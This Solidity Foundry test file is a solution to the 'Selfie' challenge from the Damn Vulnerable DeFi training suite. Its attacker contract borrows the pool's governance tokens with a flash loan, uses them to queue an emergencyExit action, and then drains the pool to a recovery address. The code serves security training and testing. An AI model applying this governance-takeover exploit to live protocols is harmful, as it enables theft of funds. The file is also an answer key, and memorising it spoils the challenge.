// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableVotes} from "../../src/DamnValuableVotes.sol";
import {SimpleGovernance} from "../../src/selfie/SimpleGovernance.sol";
import {SelfiePool} from "../../src/selfie/SelfiePool.sol";
import {IERC3156FlashBorrower} from "@openzeppelin/contracts/interfaces/IERC3156FlashBorrower.sol";

contract SelfieAttacker is IERC3156FlashBorrower {
    DamnValuableVotes public token;
    SimpleGovernance public governance;
    SelfiePool public pool;
    address public recovery;
    uint256 public actionId;

    constructor(DamnValuableVotes _token, SimpleGovernance _governance, SelfiePool _pool, address _recovery) {
        token = _token;
        governance = _governance;
        pool = _pool;
        recovery = _recovery;
    }

    function attack() external {
        uint256 amount = pool.maxFlashLoan(address(token));
        pool.flashLoan(this, address(token), amount, "");
    }

    function onFlashLoan(address, address, uint256, uint256, bytes calldata) external override returns (bytes32) {
        // Delegate votes to this contract so we have voting power
        token.delegate(address(this));

        // Queue action to drain pool
        bytes memory data = abi.encodeWithSignature("emergencyExit(address)", recovery);
        actionId = governance.queueAction(address(pool), 0, data);

        // Approve pool to take back the tokens
        token.approve(address(pool), token.balanceOf(address(this)));

        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }
}

contract SelfieChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");

    uint256 constant TOKEN_INITIAL_SUPPLY = 2_000_000e18;
    uint256 constant TOKENS_IN_POOL = 1_500_000e18;

    DamnValuableVotes token;
    SimpleGovernance governance;
    SelfiePool pool;
    SelfieAttacker attacker;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    function setUp() public {
        startHoax(deployer);
        token = new DamnValuableVotes(TOKEN_INITIAL_SUPPLY);
        governance = new SimpleGovernance(token);
        pool = new SelfiePool(token, governance);
        token.transfer(address(pool), TOKENS_IN_POOL);
        attacker = new SelfieAttacker(token, governance, pool, recovery);
        vm.stopPrank();
    }

    function test_assertInitialState() public view {
        assertEq(address(pool.token()), address(token));
        assertEq(address(pool.governance()), address(governance));
        assertEq(token.balanceOf(address(pool)), TOKENS_IN_POOL);
        assertEq(pool.maxFlashLoan(address(token)), TOKENS_IN_POOL);
        assertEq(pool.flashFee(address(token), 0), 0);
    }

    function test_selfie() public checkSolvedByPlayer {
        attacker.attack();
        vm.warp(block.timestamp + 2 days);
        governance.executeAction(attacker.actionId());
    }

    function _isSolved() private view {
        assertEq(token.balanceOf(address(pool)), 0, "Pool still has tokens");
        assertEq(token.balanceOf(recovery), TOKENS_IN_POOL, "Not enough tokens in recovery account");
    }
}
